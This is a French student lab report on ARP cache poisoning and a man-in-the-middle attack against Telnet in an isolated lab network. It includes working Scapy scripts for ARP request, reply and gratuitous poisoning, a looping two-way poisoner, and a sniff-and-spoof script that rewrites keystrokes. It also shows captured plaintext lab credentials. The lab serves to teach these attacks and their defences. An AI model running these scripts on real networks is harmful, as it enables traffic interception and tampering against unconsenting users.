# Rapport de Lab  ARP Cache Poisoning Attack (Munguia Coca, Gaspard)

## Environnement

- **Host A** : 10.9.0.5 Client Telnet
- **Host B** : 10.9.0.6  Serveur Telnet (compte `seed` / mot de passe `dees`)
- **Host M** : 10.9.0.105  Attaquant

---

## Task 1 : ARP Cache Poisoning

Objectif : faire croire à A que l'IP de B correspond à la MAC de M, en testant trois méthodes différentes.

### Task 1.A  Requête ARP (op=1)

**Script (`task1a.py`)**

```python
#!/usr/bin/env python3
from scapy.all import *

ip_A = "10.9.0.5"
ip_B = "10.9.0.6"
mac_M = "da:5e:fa:3f:3f:f4"
mac_A = "ee:de:38:52:cf:44"

E = Ether(dst=mac_A)
A = ARP()
A.op = 1
A.psrc = ip_B
A.hwsrc = mac_M
A.pdst = ip_A
A.hwdst = "00:00:00:00:00:00"

pkt = E/A
sendp(pkt)
```


### Task 1.B Réponse ARP (op=2)

**Script (`task1b.py`)**

```python
#!/usr/bin/env python3
from scapy.all import *

IP_A  = "10.9.0.5"
IP_B  = "10.9.0.6"
MAC_M = "da:5e:fa:3f:3f:f4"
MAC_A = "ee:de:38:52:cf:44"

E = Ether(dst=MAC_A)
A = ARP()
A.op    = 2
A.psrc  = IP_B
A.hwsrc = MAC_M
A.pdst  = IP_A
A.hwdst = MAC_A

pkt = E/A
sendp(pkt)
```

**Résultats**

| Scénario | Résultat |
|---|---|
| 1  B déjà dans le cache de A |  Succès  la MAC de B dans le cache de A a été remplacée par celle de M |
| 2  B absent du cache de A |  Échec  après `arp -d 10.9.0.6` puis exécution du script, `arp -n` sur A reste vide |

**Explication**

Le noyau Linux de A accepte de **mettre à jour** une entrée ARP existante à partir d'une réponse non sollicitée, mais refuse de **créer** une nouvelle entrée à partir de cette même réponse si l'IP n'était pas déjà connue. C'est une mesure de prudence partielle contre l'ARP poisoning.

### Task 1.C   Gratuitous ARP

**Script (`task1c.py`)**

```python
#!/usr/bin/env python3
from scapy.all import *

IP_B  = "10.9.0.6"
MAC_M = "da:5e:fa:3f:3f:f4"
BROADCAST_MAC = "ff:ff:ff:ff:ff:ff"

E = Ether(dst=BROADCAST_MAC)
A = ARP()
A.op    = 1
A.psrc  = IP_B
A.hwsrc = MAC_M
A.pdst  = IP_B
A.hwdst = BROADCAST_MAC

pkt = E/A
sendp(pkt)
```

**Résultats**

| Scénario | Résultat |
|---|---|
| 1  B déjà dans le cache de A | Succès MAC remplacée par celle de M |
| 2  B absent du cache de A | Succès  une nouvelle entrée a été créée avec la MAC de M |

**Capture tcpdump correspondante**

```
ARP, Request who-has 10.9.0.6 (ff:ff:ff:ff:ff:ff) tell 10.9.0.6, length 28
```

**Explication**

Contrairement à la réponse ARP classique (Task 1.B), le gratuitous ARP réussit dans les **deux scénarios**. Ce mécanisme est justement conçu pour forcer une mise à jour du cache, que l'entrée existe déjà ou non  ce qui le rend plus efficace et plus dangereux comme vecteur d'attaque.

### Synthèse Task 1

| Méthode | Scénario 1 (B en cache) | Scénario 2 (B absent) |
|---|---|---|
| 1.A  Requête | succès | succès |
| 1.B  Réponse |  succès |  échec |
| 1.C  Gratuitous |  succès |  succès |

---

## Task 2 : Man-in-the-Middle contre Telnet

### Step 1 Empoisonnement bidirectionnel

Pour intercepter le trafic dans les deux sens, M empoisonne simultanément :
- le cache de **A** : IP de B  MAC de M
- le cache de **B** : IP de A  MAC de M

Pour éviter que les caches se régénèrent avec les vraies adresses, l'empoisonnement est envoyé **en boucle** (toutes les 5 secondes) :

```python
#!/usr/bin/env python3
from scapy.all import *
import time

IP_A  = "10.9.0.5"
IP_B  = "10.9.0.6"
MAC_M = "da:5e:fa:3f:3f:f4"
MAC_A = "ee:de:38:52:cf:44"
MAC_B = "de:a7:e0:8a:65:38"

pkt_to_A = Ether(dst=MAC_A)/ARP(op=1, psrc=IP_B, hwsrc=MAC_M, pdst=IP_A, hwdst=MAC_A)
pkt_to_B = Ether(dst=MAC_B)/ARP(op=1, psrc=IP_A, hwsrc=MAC_M, pdst=IP_B, hwdst=MAC_B)

while True:
    sendp(pkt_to_A, verbose=0)
    sendp(pkt_to_B, verbose=0)
    print("Paquets d'empoisonnement envoyés (A et B)")
    time.sleep(5)
```
### Step 2 Test avec ping (IP forwarding désactivé)

Avec `sysctl net.ipv4.ip_forward=0` sur M, un ping lancé depuis A vers B échoue partiellement (environ **78% de paquets perdus** observés).

**Observation Wireshark**

```
241-245: ICMP Echo request 10.9.0.5 -> 10.9.0.6  (no response found!)
246: Who has 10.9.0.5? Tell 10.9.0.6 (duplicate use of 10.9.0.5 detected!)
247: 10.9.0.5 is at ee:de:38:52:cf:44
```

**Explication**

- Les pings échouent car les paquets ICMP, détournés vers M par le cache empoisonné, ne sont jamais retransmis à B (forwarding désactivé).
- Le taux d'échec n'est pas de 100% car le cache ARP se rafraîchit naturellement entre deux cycles d'empoisonnement (toutes les 5 secondes), laissant occasionnellement passer un paquet par le bon chemin.
- Les alertes **"Duplicate use of X detected"** apparaissent car le réseau voit coexister les vraies annonces ARP des machines légitimes et les paquets forgés de M revendiquant les mêmes IP.

### Step 3 Test avec ping (IP forwarding activé)

Avec le forwarding réactivé sur M, M agit comme un routeur transparent :

```
468: 10.9.0.5 -> 10.9.0.6  ICMP request  ttl=64  (no response found!)
469: 10.9.0.5 -> 10.9.0.6  ICMP request  ttl=63  (reply in 470)
470: 10.9.0.6 -> 10.9.0.5  ICMP reply    ttl=64
471: 10.9.0.6 -> 10.9.0.5  ICMP reply    ttl=63
```

**Explication**

Chaque échange apparaît en double avec un TTL différent (64 puis 63) : la version ttl=64 est le paquet reçu tel quel par M, la version ttl=63 est le même paquet retransmis par M vers la vraie destination (le TTL est décrémenté de 1 à chaque saut, comportement IP standard). Cela confirme que M relaie effectivement tout le trafic entre A et B.

Le noyau Linux de M génère également des messages **ICMP Redirect** vers A, un effet de bord qui pourrait potentiellement trahir l'attaque à un système de détection.

### Step 4  Interception de la session Telnet

**Connexion établie** (forwarding activé) :
```bash
telnet 10.9.0.6
login: seed
password: dees
```

**Capture Wireshark (Follow TCP Stream)**

```
login: s s e e e d d
Password:
dees
Welcome to Ubuntu 20.04.1 LTS ...
```

**Explication**

Telnet envoie **chaque caractère tapé dans un paquet TCP séparé**, sans aucun chiffrement. Même si le mot de passe ne s'affiche pas visuellement sur le terminal de A pendant la frappe, le flux réseau transmet chaque caractère en clair  démontrant une vulnérabilité majeure du protocole Telnet face au sniffing.

**Test avec forwarding désactivé après connexion établie**

Une fois la session Telnet active, la commande suivante est exécutée sur M :
```bash
sysctl net.ipv4.ip_forward=0
```

En tapant des caractères dans la fenêtre Telnet de A : **la session se fige complètement**, aucun caractère ni réponse ne s'affiche.

**Explication**

La connexion TCP avait été établie pendant que le forwarding était actif (handshake réussi). Une fois le forwarding coupé, chaque nouveau paquet contenant une frappe clavier est détourné vers M (à cause du cache ARP empoisonné) mais n'est plus retransmis vers B  le paquet est perdu, B ne reçoit jamais la frappe, et ne peut donc jamais répondre. La session reste techniquement "ouverte" mais ne progresse plus.

### Step 4 (suite)  Programme sniff-and-spoof

Objectif : remplacer chaque caractère tapé par A par un caractère fixe `Z`, avant que B ne le reçoive.

**Script (`sniff_spoof.py`)**

```python
#!/usr/bin/env python3
from scapy.all import *

IP_A  = "10.9.0.5"
IP_B  = "10.9.0.6"
MAC_A = "ee:de:38:52:cf:44"
MAC_B = "de:a7:e0:8a:65:38"

def spoof_pkt(pkt):
    if pkt[IP].src == IP_A and pkt[IP].dst == IP_B and pkt[TCP].payload:
        old_data = pkt[TCP].payload.load
        new_data = b'Z' * len(old_data)
        print(f"Intercepté: {old_data} -> remplacé par: {new_data}")

        ip_layer = pkt[IP]
        tcp_layer = pkt[TCP]

        newpkt = IP(src=ip_layer.src, dst=ip_layer.dst) / \
                  TCP(sport=tcp_layer.sport, dport=tcp_layer.dport,
                      seq=tcp_layer.seq, ack=tcp_layer.ack,
                      flags=tcp_layer.flags, window=tcp_layer.window) / \
                  Raw(load=new_data)

        del newpkt[IP].chksum
        del newpkt[IP].len
        del newpkt[TCP].chksum

        send(newpkt, verbose=0)
        print("Paquet spoofé envoyé à B.")

f = f'tcp and src host {IP_A} and dst host {IP_B}'
print("En écoute... (Ctrl+C pour arrêter)")
sniff(filter=f, prn=spoof_pkt, iface="eth0")
```

**Fonctionnement**

1. `sniff()` capture en continu le trafic TCP de A vers B sur l'interface réseau de M.
2. Chaque paquet contenant un payload (une frappe clavier) est intercepté par `spoof_pkt()`.
3. Le contenu est remplacé par autant de `Z` que de caractères originaux.
4. Un nouveau paquet IP/TCP est reconstruit avec les mêmes paramètres de session (ports, numéros de séquence/ack, flags), mais avec le payload modifié.
5. Ce paquet modifié est envoyé directement à B, à la place de l'original (qui, lui, est perdu car le forwarding reste désactivé).

**Résultat attendu** : quel que soit le caractère tapé par l'utilisateur sur A, seul `Z` s'affiche côté B.

---

## Conclusion générale de la premiere partie 

Ce lab démontre que le protocole ARP, dépourvu de tout mécanisme d'authentification, est vulnérable à des attaques de type cache poisoning par plusieurs méthodes (requête, réponse, gratuitous ARP), avec une efficacité variable selon la méthode et l'état initial du cache. Une fois le cache empoisonné dans les deux sens, l'attaquant peut se positionner en homme du milieu (MITM) et :

- intercepter et bloquer le trafic (démonstration avec le ping),
- lire des données sensibles transmises en clair (identifiants Telnet),
- modifier activement le contenu des communications en temps réel (remplacement de caractères via sniff-and-spoof).

Ces résultats illustrent l'importance de protocoles chiffrés (SSH plutôt que Telnet) et de mécanismes de sécurité au niveau de la couche liaison (comme Dynamic ARP Inspection) pour se prémunir contre ce type d'attaque.



### DNS cache poisoning 

Pour cette partie veuiller voir les screen le dig renvvoie le résultat attendue mais impossible d'avoir le cache d'empoisoinée

